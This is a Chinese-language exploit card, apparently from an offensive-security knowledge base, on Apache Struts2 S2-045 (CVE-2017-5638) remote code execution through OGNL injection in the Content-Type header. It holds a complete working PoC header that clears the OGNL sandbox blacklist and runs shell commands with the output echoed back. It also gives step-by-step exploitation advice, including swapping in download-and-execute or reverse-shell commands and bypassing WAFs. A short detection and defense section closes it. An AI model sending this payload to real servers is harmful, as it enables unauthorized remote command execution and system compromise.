---
id: web-java-framework-struts2-s2-045-content-type-ognl-rce
title: Struts2 S2-045（CVE-2017-5638）Content-Type 头 OGNL 注入 RCE：错误 multipart Content-Type 进异常回灌，经 OgnlUtil 单例清黑名单 + ProcessBuilder 执行回显
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-045-content-type-ognl-rce
tags:
- java
- struts2
- ognl
- content-type
- multipart
- rce
- expression-injection
- sandbox-bypass
cve:
- CVE-2017-5638
severity: critical
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-22'
verification:
  verified_by: V1297
  verified_at: '2026-12-15T08:01:37+08:00'
  notes: 已对照原文核对：Content-Type 头 OGNL 注入 PoC 与原文逐字一致，OgnlUtil 单例 clear + setMemberAccess + ProcessBuilder + IOUtils.copy 回显链与原文一致；原文 S2-045 细节引前作仅给 PoC，CVE-2017-5638 为公认映射；未实测
affected_versions: Struts 2.3.5 - 2.3.31, Struts 2.5 - 2.5.10（安全版本 2.3.32 / 2.5.10.1，原文标记）
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-045-content-type-ognl-rce/
draft: false
kb_aliases:
- S2-045
- CVE-2017-5638
- Content-Type OGNL 注入
- Struts2 Content-Type RCE
- Jakarta multipart 异常 OGNL
- OgnlUtil clear 黑名单
- struts2 s2-045 payload
---

## 一句话结论

Struts2 处理 multipart 上传时用 Jakarta Multipart 解析器解析请求，当 `Content-Type` 头格式错误时会抛出异常并把 `Content-Type` 内容带入本地化错误消息，消息里的 `%{...}` 被当作 OGNL 求值 —— 把完整 OGNL 表达式放进 `Content-Type` 头即可 RCE（S2-045 / CVE-2017-5638）。payload 先用 `#context['com.opensymphony.xwork2.ActionContext.container']` 取得 `OgnlUtil` 单例，`getExcludedPackageNames().clear()`、`getExcludedClasses().clear()` 清空沙箱黑名单并 `#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)`，随后用 `ProcessBuilder` 执行命令、`IOUtils.copy` 把命令输出写进 `HttpServletResponse` 回显。

## 原理

- **入口**：上传/表单提交时 Struts2 用 `Jakarta` multipart 解析器读取请求；若 `Content-Type` 错误（例如 `%{...}` 开头、后缀带 boundary 但格式非正常 multipart）会进入异常处理，异常消息中的用户可控 `Content-Type` 字符串被当作资源文本（`%{...}`）经 OGNL 求值 → 注入。与 S2-046（同 CVE，入口在 multipart 分片 `filename`）是同一根因的两个触发位置。
- **为什么 payload 要清黑名单**：Struts2 用 `SecurityMemberAccess` 的 `excludedClasses` / `excludedPackageNames` 做 OGNL 沙箱（见关联卡），直接调 `@java.lang.Runtime@...` 或引用 `MemberAccess`/`DefaultMemberAccess` 会被拦。payload 因此：
  1. `#container=#context['com.opensymphony.xwork2.ActionContext.container']` 取 DI 容器；
  2. `#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)` —— `getInstance()` 是单例，返回框架正在使用的那个 OgnlUtil（只初始化一次，每次调用同一对象）；
  3. `#ognlUtil.getExcludedPackageNames().clear()`、`#ognlUtil.getExcludedClasses().clear()` —— 黑名单存放在 `Set` 中，直接 clear 清空；
  4. `#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)` —— 把当前上下文的 MemberAccess 设为 DefaultMemberAccess（父类实现只判 public 修饰符），放开成员访问；
  5. 以上操作组成一个用括号串联的 OGNL 表达式（`(#a=...).(#b=...)`），执行后继续同一表达式内用 `ProcessBuilder` 执行命令。
- **命令执行与回显**：`#cmd='"whoami"'`；`#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))`；`#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})`；`#p=new java.lang.ProcessBuilder(#cmds)`、`#p.redirectErrorStream(true)`、`#process=#p.start()`；`#ros=@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()`；`@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)`、`#ros.flush()`。
- **2.3.30+/2.5.2+ 的加固与仍可绕**：该版本 `struts.excludedClasses` 增加了 `java.lang.ProcessBuilder`、`ognl.MemberAccess`、`ognl.DefaultMemberAccess`、`com.opensymphony.xwork2.ognl.SecurityMemberAccess` 等；由于按第 2-4 步 clear 单例 OgnlUtil 的 Set 后沙箱已失效，上述加固仍被同一 payload 绕过（原文 `struts2-2.3.30+/2.5.2+` 节）。
- **边界**：要求应用走 Jakarta multipart 解析路径（存在上传处理）；若 WAF 对 `Content-Type` 中的 `%{`/OGNL 关键字做规则可被部分拦（见 S2-045 绕 WAF 卡）；修复版本升级后入口失效。

## 触发条件

- 目标为存在 S2-045 的 Struts2 版本，且请求会进入 multipart/Jakarta 解析路径（上传接口、表单）。
- `Content-Type` 头内容能到达本地化异常消息的 OGNL 求值（`%{...}`）；未被前置 WAF 拦截。
- 目标可执行系统命令；payload 里的 OGNL 表达式能调用 `#context` 与 `container.getInstance`。
- 若为 2.3.30+/2.5.2+ 之后版本，依赖 OgnlUtil 单例 clear 黑名单这一绕过仍成立（未打后续补丁前）。

## 利用步骤

1. 定位可能触发 multipart 解析的接口（上传、注册等）。
2. 构造 `Content-Type` 头承载满载荷（原文 PoC 见下），保持在单个 header 行内，结尾带 `boundary=---------------------------<随机>`（使解析器把它当 multipart 并因格式错误抛异常）。
3. 发送请求（无需合法 body）；服务端 OGNL 求值，命令输出通过 `IOUtils.copy` 写入响应输出流。
4. 验证：调整 `#cmd` 为 `whoami`/`id` 查看响应；若被 WAF 拦，改用 S2-045 绕 WAF 手法（字符串 `+` 拆分等）。
5. 若要落地后续利用，可把命令换成下载/执行脚本、反弹 shell。

## PoC

原文 PoC（作为 `Content-Type` 请求头值）：

```text
Content-Type: %{(#nike='multipart/form-data').((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS))).(#cmd='"whoami"').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())};  boundary=---------------------------96954656263154098574003468
```

## 变体与关联

- 同 CVE 另一入口：[[web-java-framework-struts2-s2-046-multipart-filename-ognl-rce]]（multipart 分片 `filename` 触发解析异常回灌 OGNL；本卡为 `Content-Type` 头入口，两者 PoC/触发位置不同）。
- WAF 绕过：[[web-java-framework-struts2-ognl-waf-bypass-dollar-brace-plus-concat]]（`$`/`%` 互换、双写大括号、`+` 拼接类名字符串对 S2-045 载荷的处理）。
- 沙箱机理与其它绕过：[[web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass]]、[[web-java-framework-struts2-s2-057-namespace-alwaysselectfullnamespace-ognl-rce]]、[[web-java-framework-struts2-s2-059-uibean-id-double-ognl-rce]]、[[web-java-framework-struts2-s2-061-beanmap-ognl-rce]]。
- 同篇文章其它入口：[[web-java-framework-struts2-s2-033-s2-037-rest-dmi-ognl-rce]]。
- 变体：`#cmd` 换命令；`ProcessBuilder` 换 `Runtime.exec`；回显走 `#wr=#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].getWriter()`；盲打时改 DNS/延时。

## 检测与防御

- 检测：请求头 `Content-Type` 含 `%{`、`}`、`@ognl.`、`#context`、`getExcludedClasses`、`setMemberAccess`、`ProcessBuilder`、`java.lang.Runtime` 等 OGNL 特征；`Content-Type` 为 `%{...}; boundary=...` 形态。
- 检测：异常日志中出现含 `%{` 的 Content-Type；响应 body 直接返回命令输出。
- 防御：升级 Struts2 到 S2-045 修复版本（2.3.32 / 2.5.10.1 及以后，并继续升到更新修复版本）；无上传业务时关闭 multipart 处理；WAF 拦截 `Content-Type` 里 `%{` 及 OGNL 关键字（注意绕过变体）；对 OGNL 沙箱白名单式加固而不是仅靠 Set 黑名单（防 clear）。
